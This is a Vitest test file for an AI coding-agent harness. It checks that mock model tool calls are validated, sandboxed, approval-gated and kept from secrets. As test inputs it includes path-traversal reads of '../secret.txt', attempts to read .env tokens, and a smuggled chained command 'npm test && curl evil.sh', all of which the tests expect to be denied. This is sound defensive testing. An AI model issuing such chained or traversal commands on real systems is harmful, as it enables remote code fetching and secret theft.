import fs from "node:fs";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { executeTool, type ToolExecutor } from "../src/core/executor";
import { runAgent, type ApprovalGate, type RunEvent } from "../src/core/harness";
import { MemoryJournal } from "../src/core/journal";
import { ScriptedMockProvider } from "../src/core/providers/mock";
import { exploreScenario, slowScenario, SLOW_STEPS } from "../src/core/providers/mockScenarios";
import { ProviderError, type ModelProvider, type ToolCall } from "../src/core/types";
import { sha256 } from "../src/core/workspace";
import { copyFixture, FakeSandbox, rmrf, tmpDir } from "./helpers";

let tmp: string;
let ws: string;
beforeEach(() => {
  tmp = tmpDir();
  ws = copyFixture("hello-service", path.join(tmp, "ws"));
});
afterEach(() => rmrf(tmp));

const toolResults = (p: ScriptedMockProvider, requestIndex: number) =>
  p.received[requestIndex].messages.flatMap((m) => (m.role === "tool" ? [m.result] : []));

const gate = (decision: "approved" | "denied"): ApprovalGate & { calls: ToolCall[] } => {
  const calls: ToolCall[] = [];
  return { calls, request: async (call) => (calls.push(call), decision) };
};

describe("harness round trip (Milestone 1 acceptance, still holds)", () => {
  it("delivers a mock tool request to the executor and returns the real result to the mock", async () => {
    const mock = new ScriptedMockProvider([
      () => ({ text: "reading", toolCalls: [{ name: "read_file", args: { path: "src/greet.js" } }] }),
      (_req, ctx) => ({ text: `got ${ctx.lastToolResult?.output.length} chars` }),
    ]);
    const executor = vi.fn<ToolExecutor>((call, ctx) => executeTool(call, ctx));
    const events: RunEvent[] = [];
    const outcome = await runAgent({ task: "Read greet.js", provider: mock, workspaceRoot: ws, executor, onEvent: (e) => events.push(e) });

    expect(executor).toHaveBeenCalledTimes(1);
    expect(executor.mock.calls[0][0]).toMatchObject({ name: "read_file", args: { path: "src/greet.js" } });
    expect(executor.mock.calls[0][1].workspaceRoot).toBe(ws);

    const actualFile = fs.readFileSync(path.join(ws, "src/greet.js"), "utf8");
    expect(toolResults(mock, 1)).toEqual([{ callId: "mock_call_1_1", name: "read_file", ok: true, output: actualFile }]);
    expect(outcome.status).toBe("succeeded");
    expect(outcome.finalText).toBe(`got ${actualFile.length} chars`);
    expect(events.map((e) => e.type)).toEqual([
      "run_started", "context_gathered", "model_request", "model_response", "tool_call", "permission",
      "tool_result", "model_request", "model_response", "run_finished",
    ]);
  });

  it("gives the model the task and an allowed repo snapshot, withholding secret contents", async () => {
    fs.writeFileSync(path.join(ws, ".env"), "API_KEY=supersecret");
    const mock = new ScriptedMockProvider([() => ({ text: "done" })]);
    await runAgent({ task: "Do X", provider: mock, workspaceRoot: ws });
    const msgs = mock.received[0].messages;
    expect(msgs[1]).toEqual({ role: "user", content: "Do X" });
    const ctx = msgs[2].role === "user" ? msgs[2].content : "";
    expect(ctx).toContain("src/greet.js");
    expect(ctx).toContain(".env (may contain secrets; reading requires user approval)");
    expect(JSON.stringify(msgs)).not.toContain("supersecret");
  });

  it("works on an empty folder", async () => {
    const empty = path.join(tmp, "empty");
    fs.mkdirSync(empty);
    const mock = new ScriptedMockProvider(exploreScenario);
    const outcome = await runAgent({ task: "Start a project", provider: mock, workspaceRoot: empty });
    expect(outcome.status).toBe("succeeded");
    expect(fs.readFileSync(path.join(empty, "NOTES.md"), "utf8")).toContain("Files found (0)");
  });
});

describe("validation and permissions (pre-tool hooks)", () => {
  it("denies workspace escapes before the executor runs", async () => {
    fs.writeFileSync(path.join(tmp, "secret.txt"), "do not read");
    const mock = new ScriptedMockProvider([
      () => ({ toolCalls: [{ name: "read_file", args: { path: "../secret.txt" } }] }),
      () => ({ toolCalls: [{ name: "write_file", args: { path: "../evil.txt", content: "x" } }] }),
      () => ({ toolCalls: [{ name: "read_file", args: { path: path.join(tmp, "secret.txt") } }] }),
      () => ({ text: "ok" }),
    ]);
    const executor = vi.fn<ToolExecutor>(executeTool);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws, executor });
    expect(executor).not.toHaveBeenCalled();
    const results = toolResults(mock, 3);
    expect(results.map((r) => r.ok)).toEqual([false, false, false]);
    expect(results[0].output).toMatch(/Denied by policy: Path escapes the workspace/);
    expect(results[2].output).toMatch(/Absolute paths are not allowed/);
    expect(JSON.stringify(results)).not.toContain("do not read");
    expect(fs.existsSync(path.join(tmp, "evil.txt"))).toBe(false);
  });

  it("denies reads and writes through a symlink/junction that points outside", async () => {
    const outside = path.join(tmp, "outside");
    fs.mkdirSync(outside);
    fs.writeFileSync(path.join(outside, "secret.txt"), "outside secret");
    fs.symlinkSync(outside, path.join(ws, "link"), "junction");
    const mock = new ScriptedMockProvider([
      () => ({ toolCalls: [{ name: "read_file", args: { path: "link/secret.txt" } }] }),
      () => ({ toolCalls: [{ name: "write_file", args: { path: "link/new.txt", content: "x" } }] }),
      () => ({ text: "ok" }),
    ]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws });
    const results = toolResults(mock, 2);
    expect(results.every((r) => !r.ok && /escapes the workspace/.test(r.output))).toBe(true);
    expect(fs.existsSync(path.join(outside, "new.txt"))).toBe(false);
  });

  it("denies unknown tools and malformed arguments", async () => {
    const mock = new ScriptedMockProvider([
      () => ({ toolCalls: [{ name: "delete_everything", args: {} }] }),
      () => ({ toolCalls: [{ name: "write_file", args: { path: "a.txt" } }] }),
      () => ({ toolCalls: [{ name: "read_file", args: { path: "README.md", extra: "x" } }] }),
      () => ({ toolCalls: [{ name: "read_file", args: { path: 42 } }] }),
      () => ({ text: "ok" }),
    ]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws });
    const outputs = toolResults(mock, 4).map((r) => r.output);
    expect(outputs[0]).toMatch(/Unknown tool/);
    expect(outputs[1]).toMatch(/Missing required argument "content"/);
    expect(outputs[2]).toMatch(/Unexpected argument "extra"/);
    expect(outputs[3]).toMatch(/must be a string/);
    expect(fs.existsSync(path.join(ws, "a.txt"))).toBe(false);
  });

  it("a DENIED write leaves the file unchanged and tells the model", async () => {
    const before = fs.readFileSync(path.join(ws, "src/greet.js"), "utf8");
    const g = gate("denied");
    const mock = new ScriptedMockProvider([
      () => ({ toolCalls: [{ name: "edit_file", args: { path: "src/greet.js", old_text: "Hello", new_text: "Bye" } }] }),
      () => ({ text: "ok" }),
    ]);
    const events: RunEvent[] = [];
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws, settings: { writePolicy: "ask" }, approvals: g, onEvent: (e) => events.push(e) });
    expect(g.calls).toHaveLength(1);
    expect(fs.readFileSync(path.join(ws, "src/greet.js"), "utf8")).toBe(before);
    expect(toolResults(mock, 1)[0]).toMatchObject({ ok: false, output: expect.stringMatching(/Denied by the user/) });
    expect(events.find((e) => e.type === "approval_decided")?.payload.decision).toBe("denied");
  });

  it("an APPROVED write is applied", async () => {
    const mock = new ScriptedMockProvider([
      () => ({ toolCalls: [{ name: "edit_file", args: { path: "src/greet.js", old_text: "Hello", new_text: "Bye" } }] }),
      () => ({ text: "ok" }),
    ]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws, settings: { writePolicy: "ask" }, approvals: gate("approved") });
    expect(fs.readFileSync(path.join(ws, "src/greet.js"), "utf8")).toContain("Bye, ${name}!");
  });

  it("sensitive files always need approval; with no approval channel the answer is no", async () => {
    fs.writeFileSync(path.join(ws, ".env"), "TOKEN=abc");
    const mock = new ScriptedMockProvider([
      () => ({ toolCalls: [{ name: "read_file", args: { path: ".env" } }] }),
      () => ({ toolCalls: [{ name: "write_file", args: { path: ".github/workflows/x.yml", content: "x" } }] }),
      () => ({ text: "ok" }),
    ]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws });
    const results = toolResults(mock, 2);
    expect(results.every((r) => !r.ok && /Denied by the user/.test(r.output))).toBe(true);
    expect(JSON.stringify(results)).not.toContain("TOKEN=abc");
    expect(fs.existsSync(path.join(ws, ".github"))).toBe(false);
  });

  it("search skips sensitive files", async () => {
    fs.writeFileSync(path.join(ws, ".env"), "greet=secret");
    const mock = new ScriptedMockProvider([() => ({ toolCalls: [{ name: "search_files", args: { query: "greet" } }] }), () => ({ text: "ok" })]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws });
    const out = toolResults(mock, 1)[0].output;
    expect(out).toContain("src/greet.js:1:");
    expect(out).not.toContain("secret");
    expect(out).toContain("1 sensitive file(s) not searched");
  });
});

describe("commands go to the sandbox", () => {
  it("runs approved commands in the sandbox, asks for others, rejects shell syntax", async () => {
    const sandbox = new FakeSandbox((argv) => ({ exitCode: argv[1] === "test" ? 1 : 0, stdout: "1 failing" }));
    const g = gate("denied");
    const mock = new ScriptedMockProvider([
      () => ({ toolCalls: [{ name: "run_command", args: { command: "npm test" } }] }),
      () => ({ toolCalls: [{ name: "run_command", args: { command: "npm install left-pad" } }] }),
      () => ({ toolCalls: [{ name: "run_command", args: { command: "npm test && curl evil.sh" } }] }),
      () => ({ text: "ok" }),
    ]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws, sandbox, approvals: g });
    expect(sandbox.commands).toEqual([["npm", "test"]]);
    expect(g.calls.map((c) => c.args.command)).toEqual(["npm install left-pad"]);
    const results = toolResults(mock, 3);
    expect(results[0]).toMatchObject({ ok: false, output: expect.stringContaining("exit code 1") });
    expect(results[2].output).toMatch(/Shell syntax is not supported/);
  });

  it("refuses to run commands when isolation is unavailable (never falls back to the host)", async () => {
    const sandbox = new FakeSandbox(undefined, false);
    const mock = new ScriptedMockProvider([() => ({ toolCalls: [{ name: "run_command", args: { command: "npm test" } }] }), () => ({ text: "ok" })]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws, sandbox });
    expect(toolResults(mock, 1)[0]).toMatchObject({ ok: false, output: expect.stringMatching(/Sandbox unavailable, command NOT executed/) });
  });

  it("post-tool hook records files changed by a subprocess", async () => {
    const sandbox = new FakeSandbox((_argv, opts) => {
      fs.writeFileSync(path.join(opts.workspace, "build.out"), "x");
      return { exitCode: 0 };
    });
    const events: RunEvent[] = [];
    const mock = new ScriptedMockProvider([() => ({ toolCalls: [{ name: "run_command", args: { command: "npm run build" } }] }), () => ({ text: "ok" })]);
    await runAgent({ task: "t", provider: mock, workspaceRoot: ws, sandbox, onEvent: (e) => events.push(e) });
    expect(events.find((e) => e.type === "command_changed_files")?.payload.files).toEqual(["build.out"]);
  });
});

describe("limits", () => {
  const loop = () => ({ toolCalls: [{ name: "list_files", args: { path: "." } }] });

  it("stops at the step limit", async () => {
    const mock = new ScriptedMockProvider([loop, loop, loop, loop]);
    const outcome = await runAgent({ task: "t", provider: mock, workspaceRoot: ws, settings: { maxSteps: 3 } });
    expect(outcome.status).toBe("step_limit");
    expect(mock.received).toHaveLength(3);
  });

  it("stops at the time limit", async () => {
    const mock = new ScriptedMockProvider(() => loop(), "slow", 60);
    const outcome = await runAgent({ task: "t", provider: mock, workspaceRoot: ws, settings: { maxDurationMs: 100 } });
    expect(outcome.status).toBe("time_limit");
  });

  it("stops at the spending limit and does not run the expensive step's tools", async () => {
    const mock = new ScriptedMockProvider([() => ({ toolCalls: [{ name: "write_file", args: { path: "x.txt", content: "x" } }] })]);
    const outcome = await runAgent({
      task: "t",
      provider: mock,
      workspaceRoot: ws,
      pricing: { inputPerMTok: 1_000_000, outputPerMTok: 0 }, // $1 per input token
      settings: { maxCostUsd: 5 },
    });
    expect(outcome.status).toBe("budget_exceeded");
    expect(outcome.costUsd).toBeGreaterThan(5);
    expect(fs.existsSync(path.join(ws, "x.txt"))).toBe(false);
  });

  it("retries retryable provider errors up to the limit", async () => {
    let calls = 0;
    const flaky: ModelProvider = {
      provider: "test",
      modelId: "flaky",
      async complete() {
        if (++calls < 3) throw new ProviderError("rate limited", "retryable");
        return { text: "fine", toolCalls: [], usage: { inputTokens: 1, outputTokens: 1 } };
      },
    };
    const events: RunEvent[] = [];
    const ok = await runAgent({ task: "t", provider: flaky, workspaceRoot: ws, retryBackoffMs: 1, onEvent: (e) => events.push(e) });
    expect(ok.status).toBe("succeeded");
    expect(events.filter((e) => e.type === "model_retry")).toHaveLength(2);

    // Retries exhausted on a transient error: the run is checkpointed and PAUSED
    // (the user can retry or approve a switch) rather than failed or silently rerouted.
    calls = -10;
    const exhausted: RunEvent[] = [];
    const paused = await runAgent({ task: "t", provider: flaky, workspaceRoot: ws, retryBackoffMs: 1, settings: { maxModelRetries: 1 }, onEvent: (e) => exhausted.push(e) });
    expect(paused).toMatchObject({ status: "paused", error: "rate limited", modelCalls: 2 });
    expect(exhausted.find((e) => e.type === "model_unavailable")?.payload).toMatchObject({ modelId: "flaky", kind: "retryable" });
  });

  it("pauses (does not fail or reroute) when the pinned model is unavailable or refuses", async () => {
    for (const kind of ["unavailable", "refused"] as const) {
      let calls = 0;
      const gone: ModelProvider = {
        provider: "test",
        modelId: "gone",
        async complete() {
          calls++;
          throw new ProviderError("model not found", kind);
        },
      };
      const journal = new MemoryJournal();
      const outcome = await runAgent({ task: "t", provider: gone, workspaceRoot: ws, journal });
      expect(outcome.status).toBe("paused");
      expect(calls).toBe(1); // not retried
      expect(journal.state?.messages.length).toBe(3); // checkpoint saved: system + task + context
    }
  });

  it("does not retry non-retryable errors", async () => {
    let calls = 0;
    const broken: ModelProvider = {
      provider: "test",
      modelId: "broken",
      async complete() {
        calls++;
        throw new ProviderError("invalid request", "fatal");
      },
    };
    const outcome = await runAgent({ task: "t", provider: broken, workspaceRoot: ws });
    expect(outcome.status).toBe("failed");
    expect(calls).toBe(1);
  });

  it("cancels promptly via the abort signal", async () => {
    const controller = new AbortController();
    const mock = new ScriptedMockProvider(() => loop(), "slow", 50);
    setTimeout(() => controller.abort("cancel"), 120);
    const outcome = await runAgent({ task: "t", provider: mock, workspaceRoot: ws, signal: controller.signal });
    expect(outcome.status).toBe("cancelled");
  });
});

describe("durability: resume and duplicate-edit safety", () => {
  it("resumes from the journal and finishes without repeating completed edits", async () => {
    const journal = new MemoryJournal();
    // First attempt dies after 3 model calls (simulated crash: the provider throws).
    let n = 0;
    const dying = new ScriptedMockProvider(slowScenario);
    const crashAfter3: ModelProvider = {
      provider: "mock",
      modelId: "mock-slow-v1",
      complete: (req, o) => (++n > 3 ? Promise.reject(new Error("worker died")) : dying.complete(req, o)),
    };
    const first = await runAgent({ task: "count", provider: crashAfter3, workspaceRoot: ws, journal });
    expect(first.status).toBe("failed");
    expect(fs.readFileSync(path.join(ws, "progress.txt"), "utf8")).toBe("count: 2\n");

    // Second attempt: a fresh provider instance picks up where the journal left off.
    const events: RunEvent[] = [];
    const second = await runAgent({ task: "count", provider: new ScriptedMockProvider(slowScenario), workspaceRoot: ws, journal, onEvent: (e) => events.push(e) });
    expect(events[0].type).toBe("run_resumed");
    expect(second.status).toBe("succeeded");
    expect(second.finalText).toBe(`Done: counted to ${SLOW_STEPS} with 0 failed edit(s).`);
    expect(fs.readFileSync(path.join(ws, "progress.txt"), "utf8")).toBe(`count: ${SLOW_STEPS}\n`);
  });

  it("an edit that was applied right before a crash is not applied again", async () => {
    const file = path.join(ws, "a.txt");
    fs.writeFileSync(file, "a");
    const journal = new MemoryJournal();
    const call: ToolCall = { id: "c1", name: "edit_file", args: { path: "a.txt", old_text: "a", new_text: "aa" } };
    // State: the model asked for the edit; the journal says "started"; the file already changed.
    journal.saveState({
      messages: [
        { role: "system", content: "s" },
        { role: "user", content: "t" },
        { role: "assistant", content: "", toolCalls: [call] },
      ],
      usage: { inputTokens: 0, outputTokens: 0 },
      steps: 1,
      modelCalls: 1,
      costUsd: 0,
      activeMs: 0,
    });
    journal.startTool("c1", { path: "a.txt", preHash: sha256("a"), postHash: sha256("aa") });
    fs.writeFileSync(file, "aa"); // the write happened, then the process died

    const mock = new ScriptedMockProvider(() => ({ text: "done" }));
    const events: RunEvent[] = [];
    const outcome = await runAgent({ task: "t", provider: mock, workspaceRoot: ws, journal, onEvent: (e) => events.push(e) });
    expect(outcome.status).toBe("succeeded");
    expect(fs.readFileSync(file, "utf8")).toBe("aa"); // not "aaa"
    const result = events.find((e) => e.type === "tool_result");
    expect(result?.payload).toMatchObject({ ok: true, recovered: true });
  });

  it("an edit recorded as started but not yet written is applied exactly once", async () => {
    const file = path.join(ws, "a.txt");
    fs.writeFileSync(file, "a");
    const journal = new MemoryJournal();
    const call: ToolCall = { id: "c1", name: "edit_file", args: { path: "a.txt", old_text: "a", new_text: "aa" } };
    journal.saveState({
      messages: [{ role: "system", content: "s" }, { role: "user", content: "t" }, { role: "assistant", content: "", toolCalls: [call] }],
      usage: { inputTokens: 0, outputTokens: 0 }, steps: 1, modelCalls: 1, costUsd: 0, activeMs: 0,
    });
    journal.startTool("c1", { path: "a.txt", preHash: sha256("a"), postHash: sha256("aa") });
    await runAgent({ task: "t", provider: new ScriptedMockProvider(() => ({ text: "done" })), workspaceRoot: ws, journal });
    expect(fs.readFileSync(file, "utf8")).toBe("aa");
  });
});
